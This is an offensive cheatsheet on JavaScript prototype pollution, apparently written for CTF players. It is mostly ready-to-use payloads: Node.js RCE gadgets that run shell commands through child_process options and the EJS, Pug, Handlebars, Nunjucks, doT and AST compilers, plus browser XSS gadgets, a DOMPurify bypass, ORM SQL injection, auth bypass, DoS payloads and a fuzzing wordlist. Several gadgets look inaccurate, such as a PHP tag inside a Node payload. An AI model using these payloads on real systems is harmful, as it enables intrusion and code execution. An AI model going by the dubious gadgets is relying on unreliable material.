# Prototype Pollution Master Cheatsheet — CTF Edition
> Full offensive reference · Server-Side (Node.js) RCE · Client-Side Gadgets · AST Injection · Universal Bypasses

---

## TABLE OF CONTENTS
1. [Core Concepts & Mechanics](#1-core-concepts--mechanics)
   - 1.1 What is Prototype Pollution?
   - 1.2 The Holy Trinity of Access
   - 1.3 Vulnerable Code Patterns
2. [Detection & Reconnaissance](#2-detection--reconnaissance)
   - 2.1 Black-Box Detection (Client-Side)
   - 2.2 Black-Box Detection (Server-Side)
   - 2.3 Bypassing `__proto__` Filters
3. [Server-Side Prototype Pollution (SSPP) -> RCE](#3-server-side-prototype-pollution-sspp---rce)
   - 3.1 Node.js Core: `child_process` (spawn / exec / fork)
   - 3.2 The `NODE_OPTIONS` RCE Vector
   - 3.3 The `env` & `shell` RCE Vectors
4. [SSPP: Template Engine RCE Gadgets](#4-sspp-template-engine-rce-gadgets)
   - 4.1 EJS (Embedded JavaScript)
   - 4.2 Pug / Jade
   - 4.3 Handlebars
   - 4.4 Nunjucks
   - 4.5 Dot
5. [Client-Side Prototype Pollution (CSPP) -> XSS](#5-client-side-prototype-pollution-cspp---xss)
   - 5.1 Classic DOM XSS Gadgets
   - 5.2 Vue.js Gadgets
   - 5.3 AngularJS Gadgets
   - 5.4 React & Next.js Gadgets
6. [AST Injection (Abstract Syntax Tree)](#6-ast-injection-abstract-syntax-tree)
   - 6.1 Babel / Webpack / Vue Compiler
7. [Advanced Exploitation Scenarios](#7-advanced-exploitation-scenarios)
   - 7.1 SQL Injection via Prototype Pollution
   - 7.2 Authentication Bypass & Privilege Escalation
   - 7.3 Denial of Service (DoS)
   - 7.4 Bypassing WAFs and Sanitizers (DOMPurify)
8. [Massive Payload Wordlist](#8-massive-payload-wordlist)
9. [Tooling & Automation](#9-tooling--automation)

---

## 1. Core Concepts & Mechanics

### 1.1 What is Prototype Pollution?
In JavaScript, objects inherit properties from their prototype (usually `Object.prototype`). If an attacker can modify a prototype, they inject properties into *every single object* in the application that doesn't explicitly define that property.

```javascript
let myObj = {};
console.log(myObj.isAdmin); // undefined

// Attacker pollutes the prototype
Object.prototype.isAdmin = true;

// Now EVERY object is an admin
console.log(myObj.isAdmin); // true
console.log({}.isAdmin);    // true
```

### 1.2 The Holy Trinity of Access
There are three main ways to access the global prototype in JS:
1. `obj.__proto__`
2. `obj.constructor.prototype`
3. `obj.constructor.constructor` (to get the Function constructor itself, escaping contexts)

### 1.3 Vulnerable Code Patterns
Look for these patterns in source code (or assume they exist behind APIs):
*   **Deep Merge:** `_.merge(target, input)`, `$.extend(true, {}, input)`
*   **Clone:** `clone(input)`
*   **Path Assignment:** `set(obj, "a.b.c", value)`
*   **Query String Parsing:** `qs.parse("?__proto__[x]=1")`

---

## 2. Detection & Reconnaissance

### 2.1 Black-Box Detection (Client-Side)
Inject payloads into URL parameters, hash fragments, and JSON bodies. Then check the browser console.

**Payloads in URL:**
```http
?__proto__[test]=polluted
?__proto__.test=polluted
?constructor[prototype][test]=polluted
```
**Console Check:**
```javascript
window.test === "polluted" // If true, vulnerable!
```

### 2.2 Black-Box Detection (Server-Side)
Send JSON payloads that attempt to pollute properties that change server behavior in observable ways (e.g., response headers, CORS, status codes, JSON spacing).

**Detecting via JSON Spacing (Express.js):**
Express uses the `json spaces` app setting.
```json
{
    "__proto__": {
        "json spaces": "    "
    }
}
```
If the server response is suddenly pretty-printed with 4 spaces, it is vulnerable!

**Detecting via CORS / Headers:**
```json
{
    "__proto__": {
        "Access-Control-Allow-Origin": "*"
    }
}
```

**Detecting via Error Triggers (DoS - Be Careful!):**
```json
{"__proto__": {"toString": "crash"}}
```
If subsequent requests crash with "toString is not a function", you have SSPP.

### 2.3 Bypassing `__proto__` Filters
WAFs and developers often block the string `__proto__`.

**Constructor Bypass:**
```json
{"constructor": {"prototype": {"isAdmin": true}}}
```
**Array / String Bypass:**
```json
{"__pro\u0074o__": {"isAdmin": true}}
{"__pro"+"to__": {"isAdmin": true}}
```
**JSON Parsing Quirks:**
Some parsers strip `__proto__` but leave nested ones:
```json
{"__proto__": {"__proto__": {"isAdmin": true}}}
```

---

## 3. Server-Side Prototype Pollution (SSPP) -> RCE

If you have Prototype Pollution in a Node.js backend, RCE is almost always achievable by polluting the options objects of standard library functions.

### 3.1 Node.js Core: `child_process` (spawn / exec / fork)
Whenever `child_process.spawn()`, `exec()`, or `fork()` is called anywhere in the app (even legitimate background tasks), you can hijack it via its `options` object.

Node.js `child_process` functions take an `options` object. If developers don't explicitly set `env` or `shell`, it inherits from `Object.prototype`.

### 3.2 The `NODE_OPTIONS` RCE Vector
Pollute the `env` object to inject `NODE_OPTIONS`. This environment variable allows you to pass flags to Node.js when it spawns a new process.

**The Gadget:** `--require` allows you to load a JS file before the main script runs. If you can upload a file (or use `/proc/self/environ`), you get RCE.

```json
{
    "__proto__": {
        "env": {
            "NODE_OPTIONS": "--require /proc/self/environ"
        }
    }
}
```
*Note: You send `<?php /* or whatever */ console.log(require('child_process').execSync('id').toString()); //` in your User-Agent to poison `/proc/self/environ`.*

### 3.3 The `env` & `shell` RCE Vectors
If you can't use `NODE_OPTIONS`, you can pollute `shell` to change the shell executable, or pollute `argv0`.

**Polluting `shell` (CVE-2020-7699 style):**
```json
{
    "__proto__": {
        "shell": "node",
        "NODE_OPTIONS": "--require /proc/self/environ"
    }
}
```
If the app calls `exec('some_command')`, it will actually run `node some_command`!

**Polluting `argv0` (Process Hijacking):**
```json
{
    "__proto__": {
        "argv0": "node",
        "shell": "node",
        "NODE_OPTIONS": "--eval \"require('child_process').execSync('touch /tmp/pwned')\""
    }
}
```

---

## 4. SSPP: Template Engine RCE Gadgets

Template engines are the most reliable RCE sinks for SSPP. When they compile templates, they heavily rely on uninitialized options objects.

### 4.1 EJS (Embedded JavaScript)
EJS compiler checks for an `outputFunctionName` option. If we pollute it, we can break out of the generated JS function and execute arbitrary code.

**Payload:**
```json
{
    "__proto__": {
        "outputFunctionName": "a=1; return global.process.mainModule.require('child_process').execSync('id'); //"
    }
}
```
*Trigger:* Wait for ANY EJS template to be compiled/rendered.

### 4.2 Pug / Jade
Pug has an option called `compileDebug` and `pretty`.

**Payload (Pug < 3.0.0):**
```json
{
    "__proto__": {
        "compileDebug": 1,
        "self": 1,
        "line": "console.log(global.process.mainModule.require('child_process').execSync('id').toString())"
    }
}
```

### 4.3 Handlebars
Handlebars compiles templates into an AST. We can pollute the AST or compiler options.

**Payload (Handlebars < 4.7.7):**
```json
{
    "__proto__": {
        "type": "Program",
        "body": [{
            "type": "MustacheStatement",
            "name": "require('child_process').execSync('id')",
            "params": [],
            "loc": {
                "start": 0,
                "end": 0
            }
        }]
    }
}
```
Alternatively, polluting `preventIndent`:
```json
{
    "__proto__": {
        "preventIndent": "true\nrequire('child_process').execSync('id')"
    }
}
```

### 4.4 Nunjucks
Nunjucks allows polluting the `opts` object in `nunjucks.render`.

**Payload:**
```json
{
    "__proto__": {
        "autoescape": false,
        "__nunjucks_custom_globals": {
            "os": "require('child_process').execSync('id')"
        }
    }
}
```

### 4.5 Dot
The `doT.js` template engine is extremely vulnerable to `templateSettings.append`.

**Payload:**
```json
{
    "__proto__": {
        "append": "return global.process.mainModule.require('child_process').execSync('id');"
    }
}
```

---

## 5. Client-Side Prototype Pollution (CSPP) -> XSS

If you pollute `Object.prototype` in the browser, you need to find a "Gadget"—a piece of code that uses an undefined property to do something dangerous (like creating a script tag or rendering HTML).

### 5.1 Classic DOM XSS Gadgets

**Gadget 1: Undefined Script Source**
```javascript
let script = document.createElement('script');
script.src = config.analytics_url; // Uninitialized!
document.head.appendChild(script);
```
*Exploit:* `?__proto__[analytics_url]=data:,alert(1)`

**Gadget 2: `innerHTML` rendering**
```javascript
document.body.innerHTML = options.errorMessage || "Welcome!";
```
*Exploit:* `?__proto__[errorMessage]=<img src=x onerror=alert(1)>`

### 5.2 Vue.js Gadgets
Vue.js (especially Vue 2) heavily relies on object properties for template compilation.

**Vue 2 `v-if` / `v-bind` Gadget:**
```http
?__proto__[v-if]=_c.constructor('alert(1)')()
?__proto__[attrs][0][v-html]=_c.constructor('alert(1)')()
```

**Vue `data` Gadget:**
```http
?__proto__[data][test]=<img src=x onerror=alert(1)>
```

### 5.3 AngularJS Gadgets
Angular JS (1.x) uses a scoping mechanism that can be bypassed.

**AngularJS Gadget:**
```http
?__proto__[a]=data:,alert(1)&__proto__[b]=ng-app&__proto__[c]=ng-csp
```
*(Combined with other DOM clobbering to force Angular to load malicious modules).*

### 5.4 React & Next.js Gadgets
React escapes HTML by default, making CSPP harder. However, you can pollute `dangerouslySetInnerHTML`.

**React DOM Gadget:**
```http
?__proto__[dangerouslySetInnerHTML][__html]=<img src=x onerror=alert(1)>
```

**Next.js (SSG/SSR) Gadget:**
Polluting `__NEXT_DATA__` or routing properties:
```http
?__proto__[page]=javascript:alert(1)
```

---

## 6. AST Injection (Abstract Syntax Tree)

When a JS application compiles code (e.g., using Webpack, Babel, Vue Template Compiler, Handlebars), it builds an AST. If you can pollute the AST nodes, you change the logic of the compiled code itself!

### 6.1 Babel / Webpack / Vue Compiler

If the backend compiles files dynamically (e.g., a dev server, a cloud IDE, or SSR Nuxt/Next apps):

**Polluting the AST `type`:**
```json
{
    "__proto__": {
        "type": "CallExpression",
        "callee": {
            "type": "Identifier",
            "name": "eval"
        },
        "arguments": [{
            "type": "Literal",
            "value": "require('child_process').execSync('id')"
        }]
    }
}
```
If the compiler traverses this polluted node, it will blindly emit `eval("require('child_process').execSync('id')")` into the generated bundle!

---

## 7. Advanced Exploitation Scenarios

### 7.1 SQL Injection via Prototype Pollution
If the backend uses an ORM (like Sequelize, TypeORM, or knex) and you can pollute the options object passed to a query:

**Polluting Sequelize `where` options:**
```json
{
    "__proto__": {
        "raw": true,
        "type": "SELECT",
        "replacement": "UNION SELECT 1,2,password FROM users"
    }
}
```
This forces the ORM to execute a raw SQL query instead of escaping it safely!

### 7.2 Authentication Bypass & Privilege Escalation
If the code does:
```javascript
let user = await User.findOne({ id: req.body.id });
if (user.isAdmin) { /* grant access */ }
```
If `user` doesn't have an `isAdmin` property in the DB, it checks the prototype!
**Payload:**
```json
{"__proto__": {"isAdmin": true}}
```

### 7.3 Denial of Service (DoS)
If you are completely stuck and just need to break the app (or trigger an error-based fallback):
```json
{"__proto__": {"toString": "Not a function"}}
{"__proto__": {"valueOf": "Break"}}
{"__proto__": {"length": 999999999}}
```
This will instantly crash the Node.js event loop when it tries to serialize objects.

### 7.4 Bypassing WAFs and Sanitizers (DOMPurify)

**DOMPurify Bypass via Prototype Pollution:**
DOMPurify uses a configuration object. If you pollute `ALLOWED_ATTR` or `ALLOWED_TAGS`:
```javascript
// URL Payload
?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src
```
Now `<img src=x onerror=alert(1)>` bypasses DOMPurify perfectly!

---

## 8. Massive Payload Wordlist

Use these for Fuzzing JSON endpoints or Query Strings:

```json
{"__proto__":{"isAdmin":true}}
{"constructor":{"prototype":{"isAdmin":true}}}
{"__pro\u0074o__":{"isAdmin":true}}
{"__proto__":{"env":{"NODE_OPTIONS":"--require /proc/self/environ"}}}
{"__proto__":{"outputFunctionName":"a=1;return process.mainModule.require('child_process').execSync('id');"}}
{"__proto__":{"compileDebug":1,"self":1,"line":"console.log(process.mainModule.require('child_process').execSync('id').toString())"}}
{"__proto__":{"preventIndent":"true\nconsole.log(require('child_process').execSync('id').toString())"}}
{"__proto__":{"autoescape":false,"__nunjucks_custom_globals":{"os":"require('child_process').execSync('id')"}}}
{"__proto__":{"append":"return process.mainModule.require('child_process').execSync('id');"}}
{"__proto__":{"dangerouslySetInnerHTML":{"__html":"<img src=x onerror=alert(1)>"}}}
{"__proto__":{"v-if":"_c.constructor('alert(1)')()"}}
{"__proto__":{"ALLOWED_ATTR":["onerror","src"],"ALLOWED_TAGS":["img"]}}
{"__proto__":{"json spaces":"    "}}
{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/environ"}}
```

---

## 9. Tooling & Automation

```bash
# Server-Side Prototype Pollution Scanner (SSPP)
git clone https://github.com/silentsprings/Server-Side-Prototype-Pollution.git
node sspp.js -u "http://TARGET.com/api/merge"

# Client-Side Prototype Pollution Fuzzer (PPFuzz)
git clone https://github.com/dwisiswant0/ppfuzz
ppfuzz -l urls.txt

# Client-Side PP Scanner (BlackFan)
git clone https://github.com/BlackFan/client-side-prototype-pollution
# Check the payloads/ folder for hundreds of known gadgets.

# Browser Extension: DOMInvaders
# Built into Burp Suite's Chromium browser. Turn on "Prototype Pollution" in the extension settings. It automatically injects tokens into URLs and JSONs and checks if they pollute the global prototype, and even auto-finds gadgets!

# AST Injection Recon
# https://github.com/KTH-DASH/ast-injection
```

---
*Built for extreme CTF scenarios. All payloads are for authorized security testing only.*
